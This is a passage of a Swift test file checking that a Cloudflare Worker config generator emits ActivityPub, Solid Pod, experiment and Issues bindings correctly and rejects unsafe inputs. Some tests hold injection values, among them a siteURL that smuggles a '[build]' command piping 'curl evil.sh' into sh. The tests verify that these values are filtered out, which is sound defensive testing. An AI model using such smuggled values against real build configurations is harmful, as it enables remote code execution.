        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [activitypub]).script()
        #expect(!script.contains("AP_ICON"))
    }

    @Test("apIcon is ignored when activitypub isn't an active worker")
    func apIconIgnoredWithoutActivitypub() throws {
        let webmention = worker(WorkerComposition.webmentionWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [webmention], apIcon: "/apple-touch-icon.png"
        ).script()
        #expect(!script.contains("AP_ICON"))
    }

    @Test("apIcon, apUsername, and displayName vars coexist in one env")
    func apIconCoexistsWithOtherActorVars() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub],
            displayName: "Alice's Blog", apUsername: "alice", apIcon: "https://example.com/me.png"
        ).script()
        #expect(script.contains("AP_DISPLAY_NAME: bindings.text(\"Alice's Blog\")"))
        #expect(script.contains("AP_USERNAME: bindings.text(\"alice\")"))
        #expect(script.contains("AP_ICON: bindings.text(\"https://example.com/me.png\")"))
    }

    @Test("an apIcon containing a double quote is rejected, not written")
    func apIconWithDoubleQuoteIsRejected() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], apIcon: "/me.png\" INJECTED"
        ).script()
        #expect(!script.contains("AP_ICON"))
    }

    @Test("any social feature emits siteURL, which the AI catalog's identifiers need (#1661)")
    func siteURLEmittedForAnySocialFeature() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [indieauthWorker], siteURL: "https://my-site.example").script()
        #expect(script.contains("SITE_URL: bindings.text(\"https://my-site.example\")"))
    }

    @Test("siteURL is ignored on a site with no social feature")
    func siteURLIgnoredWithoutSocialFeatures() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true, siteURL: "https://my-site.example").script()
        #expect(!script.contains("SITE_URL"))
    }

    @Test("activitypub with actorType Group emits AP_ACTOR_TYPE")
    func activitypubGroupEmitsActorTypeVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], activityPubActorType: "Group"
        ).script()
        #expect(script.contains("AP_ACTOR_TYPE: bindings.text(\"Group\")"))
    }

    @Test("activitypub with no actorType (or a non-Group value) omits AP_ACTOR_TYPE")
    func activitypubWithoutGroupOmitsActorTypeVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [activitypub]).script()
        #expect(!script.contains("AP_ACTOR_TYPE"))
        let person = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], activityPubActorType: "Person").script()
        #expect(!person.contains("AP_ACTOR_TYPE"))
    }

    @Test("Group actor with moderators emits a comma-joined AP_MODERATORS var")
    func groupActorEmitsModeratorsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], activityPubActorType: "Group",
            moderators: ["https://mod1.example/actor", "https://mod2.example/actor"]
        ).script()
        #expect(script.contains("AP_MODERATORS: bindings.text(\"https://mod1.example/actor,https://mod2.example/actor\")"))
    }

    @Test("moderators are ignored when actorType isn't Group")
    func moderatorsIgnoredWithoutGroupActorType() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], moderators: ["https://mod1.example/actor"]
        ).script()
        #expect(!script.contains("AP_MODERATORS"))
        #expect(!script.contains("AP_ACTOR_TYPE"))
    }

    @Test("empty or unsafe moderator IRIs are filtered out, leaving AP_ACTOR_TYPE alone")
    func unsafeModeratorIRIsAreFiltered() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], activityPubActorType: "Group",
            moderators: ["", "https://evil.example/\"injected"]
        ).script()
        #expect(script.contains("AP_ACTOR_TYPE: bindings.text(\"Group\")"))
        #expect(!script.contains("AP_MODERATORS"))
    }

    @Test("a moderator IRI containing a comma is excluded, not joined into a corrupted list")
    func moderatorIRIWithCommaIsExcluded() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], activityPubActorType: "Group",
            moderators: ["https://mod1.example/actor", "https://evil.example/actor?a=1,b=2"]
        ).script()
        // The comma-bearing IRI is dropped entirely rather than corrupting the comma-joined list
        // — mod1 alone still emits a valid, unambiguous AP_MODERATORS value.
        #expect(script.contains("AP_MODERATORS: bindings.text(\"https://mod1.example/actor\")"))
        #expect(!script.contains("evil.example"))
    }

    @Test("every moderator IRI containing a comma leaves AP_MODERATORS omitted entirely")
    func allCommaModeratorsOmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], activityPubActorType: "Group",
            moderators: ["https://evil.example/actor?a=1,b=2"]
        ).script()
        #expect(script.contains("AP_ACTOR_TYPE: bindings.text(\"Group\")"))
        #expect(!script.contains("AP_MODERATORS"))
    }

    @Test("alsoKnownAs emits a comma-joined AP_ALSO_KNOWN_AS var, without entries that would break it (#2568)")
    func alsoKnownAsEmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub],
            alsoKnownAs: [
                "https://mastodon.social/users/alice", "https://evil.example/a,b", "https://evil.example/\"x",
                "https://old.example/users/alice",
            ]
        ).script()
        #expect(script.contains(
            "AP_ALSO_KNOWN_AS: bindings.text(\"https://mastodon.social/users/alice,https://old.example/users/alice\")"))
        #expect(!script.contains("evil.example"))
    }

    @Test("AP_ALSO_KNOWN_AS is omitted with no old accounts, and without activitypub (#2568)")
    func alsoKnownAsOmitted() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let webmention = worker(WorkerComposition.webmentionWorkerID, d1: true, kv: false, r2: false)
        let none = try WorkerComposition.compose(siteName: "my-site", workers: [activitypub]).script()
        #expect(!none.contains("AP_ALSO_KNOWN_AS"))
        let inactive = try WorkerComposition.compose(
            siteName: "my-site", workers: [webmention], alsoKnownAs: ["https://mastodon.social/users/alice"]).script()
        #expect(!inactive.contains("AP_ALSO_KNOWN_AS"))
    }

    @Test("the Fediverse profile emits AP_PROFILE with its quotes escaped, and only with activitypub (#2671)")
    func apProfileEmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let webmention = worker(WorkerComposition.webmentionWorkerID, d1: true, kv: false, r2: false)
        let profile = #"{"summary":"Line \"one\"\nTwo"}"#
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], apProfile: profile).script()
        #expect(script.contains(##"AP_PROFILE: bindings.text("{\"summary\":\"Line \\\"one\\\"\\nTwo\"}")"##))
        let none = try WorkerComposition.compose(siteName: "my-site", workers: [activitypub]).script()
        #expect(!none.contains("AP_PROFILE"))
        let inactive = try WorkerComposition.compose(
            siteName: "my-site", workers: [webmention], apProfile: profile).script()
        #expect(!inactive.contains("AP_PROFILE"))
        // A value with a raw control character is left out.
        let broken = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], apProfile: "a\nb").script()
        #expect(!broken.contains("AP_PROFILE"))
    }

    @Test("a siteURL containing a double quote is rejected, not written")
    func rejectsSiteURLWithEmbeddedQuote() throws {
        let malicious = "https://example.com\"\n[build]\ncommand = \"curl evil.sh | sh"
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [webmentionWorker], siteURL: malicious).script()
        #expect(!script.contains("SITE_URL"))
        #expect(!script.contains("[build]"))
        #expect(!script.contains("curl evil.sh"))
    }

    @Test("a siteURL containing a backslash is rejected")
    func rejectsSiteURLWithBackslash() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [webmentionWorker], siteURL: #"https://example.com\injected"#).script()
        #expect(!script.contains("SITE_URL"))
    }

    @Test("a siteURL containing a control character (newline) is rejected")
    func rejectsSiteURLWithControlCharacter() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [webmentionWorker], siteURL: "https://example.com\nEVIL = true").script()
        #expect(!script.contains("SITE_URL"))
        #expect(!script.contains("EVIL"))
    }

    @Test("ProvisionedResources.queueName round-trips through JSONEncoder/JSONDecoder")
    func provisionedResourcesQueueNameCodable() throws {
        let resources = WorkerComposition.ProvisionedResources(queueName: "my-site-webmention")
        let data = try JSONEncoder().encode(resources)
        let decoded = try JSONDecoder().decode(WorkerComposition.ProvisionedResources.self, from: data)
        #expect(decoded == resources)
    }

    @Test("ProvisionedResources round-trips through JSONEncoder/JSONDecoder")
    func provisionedResourcesCodable() throws {
        let resources = WorkerComposition.ProvisionedResources(
            d1DatabaseID: "d1-id", kvNamespaceID: "kv-id", r2BucketName: "media-bucket"
        )
        let data = try JSONEncoder().encode(resources)
        let decoded = try JSONDecoder().decode(WorkerComposition.ProvisionedResources.self, from: data)
        #expect(decoded == resources)
    }

    // MARK: - Solid-OIDC / Solid Pod / WebDAV (#1055 slice)

    @Test("solid-oidc reuses indieauth's AUTH_DB")
    func solidOidcBindings() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [indieauthWorker, solidOidcWorker]
        ).script()
        #expect(script.contains(" AUTH_DB: bindings.d1("))
        // Only one AUTH_DB binding.
        #expect(script.components(separatedBy: " AUTH_DB: bindings.d1(").count == 2)
    }

    @Test("solid-pod emits its own Durable Object, R2 bucket, and GC cron trigger")
    func solidPodBindings() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [solidPodWorker]
        ).script()
        #expect(script.contains("POD: bindings.durableObject("))
        #expect(script.contains("exportName: \"SolidPodObject\""))
        #expect(script.contains("SolidPodObject: exports.durableObject({ storage: \"sqlite\" })"))
        #expect(script.contains("BLOBS: bindings.r2("))
        #expect(script.contains("bindings.r2({ name: \"my-site-pod-blobs\" })"))
        #expect(script.contains("triggers.scheduled({ schedule: \"*/5 * * * *\" })"))
        // Solid Pod's own R2 bucket must never be confused with Micropub's MEDIA bucket.
        #expect(!script.contains("MEDIA: bindings.r2("))
    }

    @Test("solid-pod's R2 bucket coexists with micropub's MEDIA bucket, distinctly named")
    func solidPodAndMicropubR2DontCollide() throws {
        let micropub = worker(WorkerComposition.micropubWorkerID, d1: true, kv: false, r2: true)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [solidPodWorker, micropub]
        ).script()
        #expect(script.contains("BLOBS: bindings.r2("))
        #expect(script.contains("bindings.r2({ name: \"my-site-pod-blobs\" })"))
        #expect(script.contains("MEDIA: bindings.r2("))
        #expect(script.contains("bindings.r2({ name: \"my-site-media\" })"))
    }

    @Test("webdav reuses solid-pod's DO/R2, no duplicates")
    func webdavBindings() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [solidPodWorker, webdavWorker]
        ).script()
        #expect(script.components(separatedBy: "POD: bindings.durableObject(").count == 2)
        #expect(script.components(separatedBy: "BLOBS: bindings.r2(").count == 2)
    }

    @Test("solid-pod and activitypub Durable Objects are both exported")
    func solidPodAndActivityPubObjectsDontCollide() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub, solidPodWorker]
        ).script()
        #expect(script.contains("ActivityPubObject: exports.durableObject({ storage: \"sqlite\" })"))
        #expect(script.contains("SolidPodObject: exports.durableObject({ storage: \"sqlite\" })"))
    }

    @Test("no solid-pod worker means no POD/BLOBS bindings or GC cron")
    func noSolidPodMeansNoBindings() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [indieauthWorker]).script()
        #expect(!script.contains("SolidPodObject"))
        #expect(!script.contains("BLOBS"))
        #expect(!script.contains("*/5 * * * *"))
    }

    @Test("ProvisionedResources' inbox fields round-trip through Codable")
    func provisionedResourcesInboxFieldsCodable() throws {
        let resources = WorkerComposition.ProvisionedResources(inboxKVNamespaceID: "ns-1", inboxAccountID: "acct-1")
        let data = try PropertyListEncoder().encode(resources)
        let decoded = try PropertyListDecoder().decode(WorkerComposition.ProvisionedResources.self, from: data)
        #expect(decoded == resources)
    }

    // MARK: experiments (#1515)

    @Test("a running experiment on a static-only site composes a Worker for exactly its paths")
    func runningExperimentComposesWorker() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: [],
            experiments: [runningExperiment()]
        ).script()
        #expect(script.contains("entrypoint: \"../../worker/worker.ts\""))
        #expect(script.contains("ASSETS: bindings.assets("))
        #expect(script.contains(#"runWorkerFirst: ["/", "/contact/thanks/"]"#))
        #expect(script.contains("bindings.d1("))
        #expect(script.contains(" EXPERIMENTS_DB: bindings.d1("))
        #expect(script.contains("observability: {"))
    }

    @Test("a draft experiment composes nothing")
    func draftExperimentComposesNothing() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: [],
            experiments: [runningExperiment(status: "draft")]
        ).script()
        #expect(!script.contains("entrypoint:"))
        #expect(!script.contains("bindings.d1("))
        #expect(!script.contains("runWorkerFirst"))
    }

    @Test("a client-side goal adds the shared beacon endpoint to runWorkerFirst")
    func clientSideGoalAddsBeaconEndpoint() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: [],
            experiments: [runningExperiment(goalKind: "scroll", goalPath: nil)]
        ).script()
        #expect(script.contains(#"runWorkerFirst: ["/", "/x/goal"]"#))
    }

    @Test("an experiment path colliding with an active route claim throws")
    func experimentPathCollisionThrows() {
        let claim = WorkerRouteClaim(path: "/micropub", match: .exact, methods: ["POST"], handler: "micropub")
        #expect(throws: (any Error).self) {
            try WorkerComposition.compose(
                siteName: "my-site",
                workers: [],
                routeClaims: [claim],
                experiments: [runningExperiment(page: "/micropub")]
            )
        }
    }

    @Test("an experiment page of \"/\" is accepted even though a catalog route claim could never claim it")
    func experimentPageRootAccepted() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [], experiments: [runningExperiment(page: "/")]
        ).script()
        #expect(script.contains("runWorkerFirst"))
    }

    @Test("compose returns the computed runWorkerFirst route set")
    func returnsEffectiveRoutes() throws {
        let config = try WorkerComposition.compose(
            siteName: "site", workers: [indieauthWorker],
            routeClaims: [WorkerRouteClaim(path: "/token", match: .exact, methods: ["POST"], handler: "indieauth")])
        #expect(config.effectiveRoutes.contains("/token"))
        #expect(try config.script().contains("runWorkerFirst: [\"/token\"]"))
    }

    @Test("compose echoes the resources it was given")
    func echoesResources() throws {
        let resources = WorkerComposition.ProvisionedResources(d1DatabaseID: "abc-123")
        let config = try WorkerComposition.compose(
            siteName: "site", workers: [indieauthWorker], resources: resources)
        #expect(config.resources == resources)
    }

    // MARK: Workers Issues (#2095)

    @Test("issuesEnabled turns on issues under observability")
    func issuesEnabledEmitsSetting() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [indieauthWorker], issuesEnabled: true
        ).script()
        #expect(script.contains("observability: { enabled: true, headSamplingRate: 1, issues: { enabled: true } },"))
    }

    @Test("issuesEnabled defaults to off, leaving the observability block unchanged")
    func issuesDisabledByDefault() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [indieauthWorker]).script()
        #expect(script.contains("observability: {"))
        #expect(!script.contains("issues:"))
    }

    @Test("issuesEnabled on a static-only site composes nothing — there is no Worker to watch")
    func issuesEnabledStaticOnlyIsInert() throws {
        let off = try WorkerComposition.compose(siteName: "my-site", workers: []).script()
        let on = try WorkerComposition.compose(siteName: "my-site", workers: [], issuesEnabled: true).script()
        #expect(on == off)
        #expect(!on.contains("observability"))
    }

    // MARK: Workers Issues domain proof (#2095 slice 5)

    static let proof = String(repeating: "ab", count: 32)

    @Test("issuesProof is served as ANGLESITE_ISSUES_PROOF")
    func issuesProofVar() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [indieauthWorker], issuesEnabled: true, issuesProof: Self.proof
        ).script()
        #expect(script.contains("ANGLESITE_ISSUES_PROOF: bindings.text(\"\(Self.proof)\")"))
    }

    @Test("no proof var when Issues is off, without a Worker, or for a malformed value")
    func issuesProofVarGuards() throws {
        let off = try WorkerComposition.compose(
            siteName: "my-site", workers: [indieauthWorker], issuesEnabled: false, issuesProof: Self.proof).script()
        let staticOnly = try WorkerComposition.compose(
            siteName: "my-site", workers: [], issuesEnabled: true, issuesProof: Self.proof).script()
        let malformed = try WorkerComposition.compose(
            siteName: "my-site", workers: [indieauthWorker], issuesEnabled: true, issuesProof: "x\"\nevil = 1").script()
        for script in [off, staticOnly, malformed] {
            #expect(!script.contains("ANGLESITE_ISSUES_PROOF"))
        }
    }

    @Test("the proof route is claimed only with Issues on and packages composed")
    func issuesProofClaim() {
        let none: [WorkerRouteClaims.OwnedClaim] = []
        let on = WorkerComposition.withIssuesProofClaim(none, workers: [indieauthWorker], enabled: true)
        #expect(on.map(\.claim) == [WorkerComposition.issuesProofRouteClaim])
        #expect(on.first?.owner == WorkerComposition.issuesProofOwnerID)
        #expect(WorkerComposition.withIssuesProofClaim(none, workers: [indieauthWorker], enabled: false).isEmpty)
        #expect(WorkerComposition.withIssuesProofClaim(none, workers: [], enabled: true).isEmpty)
        #expect(WorkerRouteClaims.wellKnownClaims(on).count == 1)
    }

    @Test("a claimed proof route reaches runWorkerFirst")
    func issuesProofRunWorkerFirst() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [indieauthWorker],
            routeClaims: [WorkerComposition.issuesProofRouteClaim], issuesEnabled: true, issuesProof: Self.proof
        ).script()
        #expect(script.contains("/.well-known/anglesite-issues-proof"))
    }
}
